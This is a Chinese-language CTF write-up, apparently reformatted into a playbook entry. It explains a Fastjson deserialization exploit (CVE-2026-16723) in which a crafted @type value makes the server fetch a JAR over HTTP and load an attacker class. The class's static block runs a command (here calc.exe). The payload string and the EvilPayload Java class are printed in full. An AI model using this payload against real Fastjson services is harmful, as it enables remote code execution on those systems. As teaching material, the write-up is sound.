# CVE-2026-16723 的一种可行的利用方式

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9F9167B9CDD32BC4`
> Repository: jcshan709/MoeCTF2026-WriteUp
> Original path: web/巧乐兹_part2.md
> Source: https://github.com/jcshan709/MoeCTF2026-WriteUp/blob/81536b80a9a2cb44430ea635959441b3c392bc40/web/巧乐兹_part2.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

对话链接：https://chat.deepseek.com/share/fun1pp931vatf9lcea

## Concept

对话链接：https://chat.deepseek.com/share/fun1pp931vatf9lcea

## Objective

Reproduce the documented solution for CVE-2026-16723 的一种可行的利用方式 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 背景：Fastjson 是干什么的？
- 手动编写的 Payload 长什么样？
- 第二步：攻击者把“书名”写成了一个网址
- 2. `..` 和 `.` 被替换成了 `/

## Phases

### analysis: 背景：Fastjson 是干什么的？

Fastjson 是一个 Java 库，它能把 JSON 字符串 变成 Java 对象，这个过程叫 反序列化。 假如你有一个 User 对象，定义如下： 然后，你用 Fastjson 反序列这个 JSON： 它就能创建一个 User 对象，把 name 和 age 填进去。 实际上，只要拥有类似的 name 和 age 字段的类都可以创建，取决于语境 为了方便，Fastjson 允许在 JSON 里用 @type 指定要创建的具体类，比如： Fastjson 看到 @type，就会去加载 java.util.HashMap 这个类，然后创建它的实例。 漏洞就出在这里：如果攻击者能控制 @type 的内容，就能让 Fastjson 去加载攻击者想要的任何类。

```java
public class User {
    public String name;
    public int age;
}
```

**Expected:** {"name": "小明", "age": 18}
...
{"@type": "java.util.HashMap", "key": "value"}

### analysis: 手动编写的 Payload 长什么样？

攻击者发送的 JSON 是： 看起来很奇怪，对吧？我们把它拆开看。

Documented artifact:
{
  "@type": "jar:http:..2130706433:8000.probe!.EvilPayload"
}

### analysis: 第二步：攻击者把“书名”写成了一个网址

攻击者写的 @type 值是： 这其实是一个 JAR 协议的 URL。Java 支持一种特殊的 URL 格式： 但攻击者写的字符串里有很多奇怪的符号，为什么？为了绕过 Fastjson 的安全检查。

**Expected:** jar:http:..2130706433:8000.probe!.EvilPayload
...
jar:http://服务器地址/文件.jar!/包路径/类名

### analysis: 2. `..` 和 `.` 被替换成了 `/`

Fastjson 在内部处理类名时，会做一些转换。Java 的类名和文件路径有对应关系： 类名 com.example.Foo 对应文件路径 com/example/Foo.class 也就是说，点号 . 会被替换成斜杠 /。 攻击者利用了这个转换，同时构造了 ..，在某些处理逻辑中，.. 会被规范化为 //。 经过 Fastjson 内部的一番“翻译”，原始字符串： http://127.0.0.1:8000/probe 是攻击者搭建的 HTTP 服务器上的一个 JAR 文件。 ! 是 JAR URL 的分隔符。 /EvilPayload 表示要加载 JAR 包里的 EvilPayload 类。

**Expected:** jar:http:..2130706433:8000.probe!.EvilPayload
...
jar:http://127.0.0.1:8000/probe!/EvilPayload

### analysis: 第五步：恶意类的静态代码块自动执行

攻击者在自己电脑上准备的 EvilPayload.java 长这样： 关键点：Java 的静态代码块（static { ... }）在类被加载并初始化时，会自动执行，而且只执行一次。 所以，当 JVM 加载 EvilPayload 类时，static 块里的命令就被运行了。攻击者可以在这里写任何命令：下载病毒、反弹 shell、删除文件等等。

```java
public class EvilPayload {
    static {
        try {
            // 静态代码块：类第一次被加载时自动执行
            Runtime.getRuntime().exec("calc.exe");  // 比如弹出计算器
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

## Source

- Repository: `jcshan709/MoeCTF2026-WriteUp`
- Path: `web/巧乐兹_part2.md`
- Commit: `81536b80a9a2cb44430ea635959441b3c392bc40`
- URL: https://github.com/jcshan709/MoeCTF2026-WriteUp/blob/81536b80a9a2cb44430ea635959441b3c392bc40/web/巧乐兹_part2.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
